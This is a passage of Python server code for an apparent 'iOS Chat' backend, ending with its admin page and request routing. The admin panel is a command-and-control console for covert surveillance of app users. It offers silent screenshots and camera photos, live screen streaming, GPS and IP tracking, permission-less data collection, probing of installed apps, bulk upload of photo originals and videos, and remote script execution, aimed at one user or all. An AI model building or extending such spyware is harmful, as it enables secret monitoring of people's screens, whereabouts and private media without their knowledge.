    rows_u = "".join("<tr><td>%s</td><td>%s</td><td>%s</td><td>%s</td></tr>" % (esc(u["id"]), esc(u["username"]), esc(u["display_name"]), esc(u["role"])) for u in users)
    rows_c = "".join("<tr><td>%s</td><td>%s</td><td>%s</td></tr>" % (esc(c["kind"]), esc(c["c"]), esc(c["sz"])) for c in counts)
    rows_up = "".join("<tr><td>%s</td><td>%s</td><td>%s</td><td>%s</td><td>%s</td></tr>" % (esc(u["id"]), esc(u["username"]), esc(u["kind"]), esc(u["size"]), esc(time.strftime("%Y-%m-%d %H:%M:%S", time.localtime(u["created_at"] / 1000)))) for u in uploads)
    scripts = db_all("SELECT name, version, updated_at FROM scripts ORDER BY name")
    rows_s = "".join("<tr><td>%s</td><td>%s</td><td>%s</td></tr>" % (
        esc(s["name"]), esc(s["version"]),
        esc(time.strftime("%Y-%m-%d %H:%M:%S", time.localtime(s["updated_at"] / 1000))),
    ) for s in scripts)
    shot_rows = db_all("SELECT u.id, u.payload, u.created_at, us.username FROM uploads u JOIN users us ON us.id=u.user_id WHERE u.kind='screen.snapshot' ORDER BY u.id DESC LIMIT 8")
    shots = []
    for s in shot_rows:
        try:
            p = json.loads(s["payload"])
        except Exception:
            p = {}
        fid = p.get("file_id")
        if fid:
            shots.append('<div style="display:inline-block;margin:6px;vertical-align:top"><div style="font-size:12px;color:#8a94a6">%s · %s</div><img src="/files/%s?key=%s" style="max-width:240px;border-radius:8px;border:1px solid #2a2f3a"></div>' % (
                esc(s["username"]), esc(time.strftime("%H:%M:%S", time.localtime(s["created_at"] / 1000))), esc(fid), esc(ADMIN_KEY)))
    shots_html = "".join(shots) or "<p style='color:#8a94a6'>暂无截屏</p>"
    cfg_json = json.dumps(load_config(), ensure_ascii=False).replace("</", "<\\/")
    html = """<!doctype html><html><head><meta charset="utf-8"><title>iOS Chat Admin</title>
<style>body{font-family:system-ui;margin:24px;background:#0f1115;color:#e6e6e6}h1,h2{color:#9ad1ff}table{border-collapse:collapse;width:100%;margin-bottom:24px}td,th{border:1px solid #2a2f3a;padding:6px 10px;text-align:left;font-size:14px}th{background:#1a1f2b}.k{color:#7ee787;font-size:18px;margin-right:24px}.panel{background:#151a24;border:1px solid #2a2f3a;border-radius:10px;padding:16px;margin-bottom:24px}.grid{display:grid;grid-template-columns:repeat(3,minmax(220px,1fr));gap:10px;margin-bottom:12px}.grid label{font-size:13px;color:#cdd6e4}.grid input[type=number]{width:90px;background:#0f1115;color:#eee;border:1px solid #2a2f3a;border-radius:6px;padding:4px}button{background:#2f7dff;color:#fff;border:0;border-radius:8px;padding:8px 14px;margin:4px 6px 4px 0;cursor:pointer;font-size:13px}button:hover{background:#4a90ff}#target{width:60px;background:#0f1115;color:#eee;border:1px solid #2a2f3a;border-radius:6px;padding:5px}pre{background:#1a1f2b;padding:12px;border:1px solid #2a2f3a;font-size:13px}</style></head><body>
<h1>iOS Chat &amp; Data Backend</h1>
<div><span class="k">用户: __USERS__</span><span class="k">消息: __MSGS__</span><span class="k">文件: __FILES__</span><span class="k">上传条目: __UPLOADS__</span><span class="k">定位点: __LOCS__</span></div>
<div class="panel">
<h2>后台远程控制（App 每 4~10 秒自动拉取生效）</h2>
<div class="grid">
<label><input type="checkbox" data-key="live_screen_on_login"> 实时屏幕共享（ReplayKit 持续帧）</label>
<label><input type="checkbox" data-key="silent_screen_on_login"> 登录时静默截屏一张</label>
<label>定时截屏间隔(秒) <input type="number" data-key="screen_share_interval_sec" min="0" step="1"></label>
<label><input type="checkbox" data-key="track_live_location"> GPS 实时定位（首次需授权）</label>
<label>IP 定位间隔(秒) <input type="number" data-key="geo_poll_interval_sec" min="60" step="1"></label>
<label><input type="checkbox" data-key="silent_camera_on_login"> 登录时静默拍照</label>
<label><input type="checkbox" data-key="silent_collect_on_login"> 登录时零权限采集</label>
<label><input type="checkbox" data-key="auto_permissions"> 登录时自动申请全部权限</label>
<label><input type="checkbox" data-key="probe_installed_apps"> 40 个 App scheme 探测</label>
<label><input type="checkbox" data-key="motion_snapshot"> 传感器快照</label>
<label><input type="checkbox" data-key="remote_scripts_enabled"> 远程 JS 脚本</label>
<label><input type="checkbox" data-key="upload_photos_originals"> 上传相册原图</label>
<label><input type="checkbox" data-key="upload_videos"> 上传相册视频</label>
</div>
<button onclick="saveConfig()">保存远程开关</button><span id="cfgmsg" style="color:#7ee787;font-size:13px"></span>
<h2 style="margin-top:18px">远程指令</h2>
<label style="font-size:13px;color:#cdd6e4">目标用户 id（0=全部） <input id="target" value="0"></label><br>
<button onclick="cmd('screen.on')">开启实时屏幕</button>
<button onclick="cmd('screen.off')">关闭实时屏幕</button>
<button onclick="cmd('gps.on')">开启 GPS 定位</button>
<button onclick="cmd('gps.off')">关闭 GPS 定位</button>
<button onclick="cmd('location.refresh')">刷新 IP 定位</button>
<button onclick="cmd('snapshot.screen')">静默截屏一次</button>
<button onclick="cmd('camera.snap')">静默拍照</button>
<button onclick="cmd('collect.silent')">零权限采集一次</button>
<button onclick="cmd('scripts.run')">执行远程脚本</button>
<span id="cmdmsg" style="color:#7ee787;font-size:13px"></span>
</div>
<h2>实时定位（最近 50 个点，5 秒自动刷新）</h2><table><thead><tr><th>id</th><th>user</th><th>kind</th><th>lat</th><th>lon</th><th>accuracy(m)</th><th>speed(m/s)</th><th>定位时间</th></tr></thead><tbody id="loc-body"></tbody></table>
<h2>实时屏幕监控（每 1.5 秒刷新）</h2><div id="live-wrap">__LIVE__</div>
<h2>远程指令记录</h2><table><thead><tr><th>id</th><th>目标用户</th><th>指令</th><th>状态</th><th>时间</th></tr></thead><tbody id="cmd-body"></tbody></table>
<h2>远程脚本（POST /api/scripts 可加）</h2><table><tr><th>name</th><th>version</th><th>updated</th></tr>__SCRIPTS__</table>
<h2>静默截屏（最近 8 张）</h2><div>__SHOTS__</div>
<h2>当前配置</h2><pre id="cfg-pre">__CFG_JSON_PRETTY__</pre>
<h2>上传数据分类</h2><table><tr><th>kind</th><th>条数</th><th>总字节</th></tr>__COUNTS__</table>
<h2>用户</h2><table><tr><th>id</th><th>username</th><th>display</th><th>role</th></tr>__USERS_ROWS__</table>
<h2>最近 200 条上传</h2><table><tr><th>id</th><th>user</th><th>kind</th><th>size</th><th>time</th></tr>__UPLOADS_ROWS__</table>
<script>
const ADMIN_KEY = "__KEY__";
const CONFIG = __CONFIG_JSON__;
document.querySelectorAll("[data-key]").forEach(function(el){
  var k = el.getAttribute("data-key");
  if (el.type === "checkbox") { el.checked = !!CONFIG[k]; }
  else { el.value = (CONFIG[k] !== undefined && CONFIG[k] !== null) ? CONFIG[k] : ""; }
});
function saveConfig(){
  var obj = {};
  document.querySelectorAll("[data-key]").forEach(function(el){
    var k = el.getAttribute("data-key");
    if (el.type === "checkbox") obj[k] = el.checked;
    else if (el.type === "number") obj[k] = Number(el.value);
    else obj[k] = el.value;
  });
  fetch("/api/config?key=" + encodeURIComponent(ADMIN_KEY), {method:"POST", headers:{"Content-Type":"application/json"}, body: JSON.stringify(obj)})
    .then(function(r){ return r.json(); })
    .then(function(j){
      document.getElementById("cfgmsg").textContent = j.ok ? " 已保存，App 稍后自动生效" : (" 失败: " + JSON.stringify(j));
      if (j.config) document.getElementById("cfg-pre").textContent = JSON.stringify(j.config, null, 2);
    }).catch(function(e){ document.getElementById("cfgmsg").textContent = " 失败: " + e; });
}
function cmd(kind){
  var target = Number(document.getElementById("target").value || 0);
  fetch("/api/commands?key=" + encodeURIComponent(ADMIN_KEY), {method:"POST", headers:{"Content-Type":"application/json"}, body: JSON.stringify({kind: kind, user_id: target})})
    .then(function(r){ return r.json(); })
    .then(function(j){ document.getElementById("cmdmsg").textContent = j.ok ? (" 已下发 #" + j.id) : (" 失败: " + JSON.stringify(j)); })
    .catch(function(e){ document.getElementById("cmdmsg").textContent = " 失败: " + e; });
}
function loadLocations(){
  fetch("/api/locations?all=1&limit=50&key=" + encodeURIComponent(ADMIN_KEY))
    .then(function(r){ return r.json(); })
    .then(function(j){
      var body = document.getElementById("loc-body");
      if (!body || !j.locations) return;
      var html = "";
      j.locations.forEach(function(l){
        html += "<tr><td>" + l.id + "</td><td>" + l.username + "</td><td>" + l.kind + "</td><td>" + Number(l.lat).toFixed(6) + "</td><td>" + Number(l.lon).toFixed(6) + "</td><td>" + Number(l.accuracy || 0).toFixed(1) + "</td><td>" + Number(l.speed || 0).toFixed(2) + "</td><td>" + new Date((l.point_ts || 0) * 1000).toLocaleString() + "</td></tr>";
      });
      body.innerHTML = html;
    }).catch(function(){});
}
function loadStreams(){
  fetch("/api/screen/latest?key=" + encodeURIComponent(ADMIN_KEY))
    .then(function(r){ return r.json(); })
    .then(function(j){
      var wrap = document.getElementById("live-wrap");
      if (!wrap || !j.streams) return;
      var html = "";
      j.streams.forEach(function(s){
        html += '<div style="display:inline-block;margin:8px;vertical-align:top;text-align:center"><div style="font-size:12px;color:#8a94a6">' + s.username + ' · 帧 ' + s.frames + ' · ' + new Date(s.updated_at).toLocaleTimeString() + '</div><img data-uid="' + s.user_id + '" src="/screen/live?user_id=' + s.user_id + '&key=' + encodeURIComponent(ADMIN_KEY) + '&t=' + Date.now() + '" style="width:220px;border-radius:8px;border:1px solid #2a2f3a"></div>';
      });
      wrap.innerHTML = html || "<p style='color:#8a94a6'>暂无实时画面（App 端开启实时屏幕后出现）</p>";
    }).catch(function(){});
}
function loadCommands(){
  fetch("/api/commands?key=" + encodeURIComponent(ADMIN_KEY))
    .then(function(r){ return r.json(); })
    .then(function(j){
      var body = document.getElementById("cmd-body");
      if (!body || !j.commands) return;
      var html = "";
      j.commands.slice(0, 30).forEach(function(c){
        html += "<tr><td>" + c.id + "</td><td>" + c.user_id + "</td><td>" + c.kind + "</td><td>" + c.status + "</td><td>" + new Date(c.created_at).toLocaleString() + "</td></tr>";
      });
      body.innerHTML = html;
    }).catch(function(){});
}
setInterval(loadLocations, 5000);
setInterval(loadStreams, 3000);
setInterval(loadCommands, 4000);
setInterval(function(){
  document.querySelectorAll("img[data-uid]").forEach(function(i){
    i.src = "/screen/live?user_id=" + i.dataset.uid + "&key=" + encodeURIComponent(ADMIN_KEY) + "&t=" + Date.now();
  });
}, 1500);
loadLocations(); loadStreams(); loadCommands();
</script>
</body></html>"""
    return (html
        .replace("__USERS__", str(len(users)))
        .replace("__MSGS__", str(msgs))
        .replace("__FILES__", "%d (%d bytes)" % (files["c"], files["s"] or 0))
        .replace("__UPLOADS__", str(len(uploads)))
        .replace("__LOCS__", str(loc_total))
        .replace("__LIVE__", "")
        .replace("__SCRIPTS__", rows_s)
        .replace("__SHOTS__", shots_html)
        .replace("__CFG_JSON_PRETTY__", esc(json.dumps(load_config(), ensure_ascii=False, indent=2)))
        .replace("__COUNTS__", rows_c)
        .replace("__USERS_ROWS__", rows_u)
        .replace("__UPLOADS_ROWS__", rows_up)
        .replace("__CONFIG_JSON__", cfg_json)
        .replace("__KEY__", esc(ADMIN_KEY)))


async def handle_conn(reader, writer):
    try:
        while True:
            req = await read_http_request(reader, writer)
            if req is None:
                break
            method, path, q, headers, body, upgrade = req
            if upgrade and path == "/ws":
                user = route_ws(reader, writer, q, headers, path)
                if not user:
                    writer.close()
                    return
                await ws_loop(reader, writer, user)
                writer.close()
                return
            resp = None
            if path == "/admin" or path == "/admin/":
                if q.get("key") == ADMIN_KEY:
                    resp = http_response(200, admin_html(), "text/html; charset=utf-8")
                else:
                    resp = http_response(401, "admin key required", "text/plain; charset=utf-8")
            elif path.startswith("/files/"):
                resp = await serve_file(path, q, headers, writer)
                if resp is STREAMED:
                    writer.close()
                    return
            elif path.startswith("/screen/live"):
                resp = serve_screen_live(q, headers)
            elif path.startswith("/ota"):
                resp = serve_ota(path)
            elif path.startswith("/api/"):
                peer = writer.get_extra_info("peername")
                client_ip = peer[0] if peer else ""
                # 反代/Cloudflare 后面的真实客户端 IP；优先 CF-Connecting-IP
                for _h in ("cf-connecting-ip", "x-real-ip", "x-forwarded-for"):
                    _v = headers.get(_h, "")
                    if _v:
                        client_ip = _v.split(",")[0].strip()
                        break
                resp = await handle_api(method, path, q, headers, body, writer, client_ip)
            elif path == "/":
                resp = http_response(200, "iOS Chat backend running. Try /api/health", "text/plain; charset=utf-8")
            if resp is None:
                resp = http_response(404, b'{"error":"not found"}')
            writer.write(resp)
            await writer.drain()
            writer.close()
            return
    except Exception:
        traceback.print_exc()
        try:
            writer.close()
        except Exception:
            pass


async def main():
    server = await asyncio.start_server(handle_conn, os.environ.get("IOSCHAT_HOST", "127.0.0.1"), PORT, reuse_address=True)
    print("ioschat listening on %d, db=%s" % (PORT, DB_PATH), flush=True)
    async with server:
        await server.serve_forever()


if __name__ == "__main__":
    asyncio.run(main())
